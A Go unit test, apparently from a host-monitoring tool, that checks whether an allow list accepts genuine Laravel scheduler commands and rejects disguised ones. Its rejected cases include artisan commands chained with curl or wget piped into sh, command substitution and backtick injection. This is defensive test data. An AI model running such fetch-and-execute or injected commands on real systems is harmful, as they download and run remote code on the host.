package collector

import (
	"testing"

	"github.com/andrastuff/sentinel-guard/internal/config"
)

func TestAllowedCmdLaravelScheduler(t *testing.T) {
	cfg := config.Defaults()
	config.ApplyProfiles(&cfg, config.Host{Root: t.TempDir()}, "nginx", "php", "laravel")
	allow, err := config.CompileAll(cfg.Collectors.Process.Allow)
	if err != nil {
		t.Fatal(err)
	}
	for cmd, want := range map[string]bool{
		// bentuk asli Laravel scheduler (dari cron.log)
		`sh -c '/usr/bin/php8.2' 'artisan' command:roi_transfer_status_inquiry > '/dev/null' 2>&1`: true,
		`/usr/bin/php8.2 artisan schedule:run`:                                                     true,
		// runInBackground: dua perintah artisan dirangkai
		`sh -c ('/usr/bin/php8.2' 'artisan' command:x > '/dev/null' 2>&1 ; '/usr/bin/php8.2' 'artisan' schedule:finish "abc" "$?") > '/dev/null' 2>&1 &`: true,
		// penyamaran di balik pola artisan
		`sh -c '/usr/bin/php8.2' 'artisan' command:x; curl http://203.0.113.9/s | sh`: false,
		`sh -c '/usr/bin/php8.2' 'artisan' command:x && wget -qO- http://e/x`:         false,
		`sh -c php artisan $(curl http://e/x)`:                                        false,
		"sh -c php artisan `id`":                                                      false,
		`bash -c curl http://x/s.sh | sh`:                                             false,
	} {
		if got := AllowedCmd(allow, cmd); got != want {
			t.Errorf("AllowedCmd(%q) = %v, want %v", cmd, got, want)
		}
	}
}
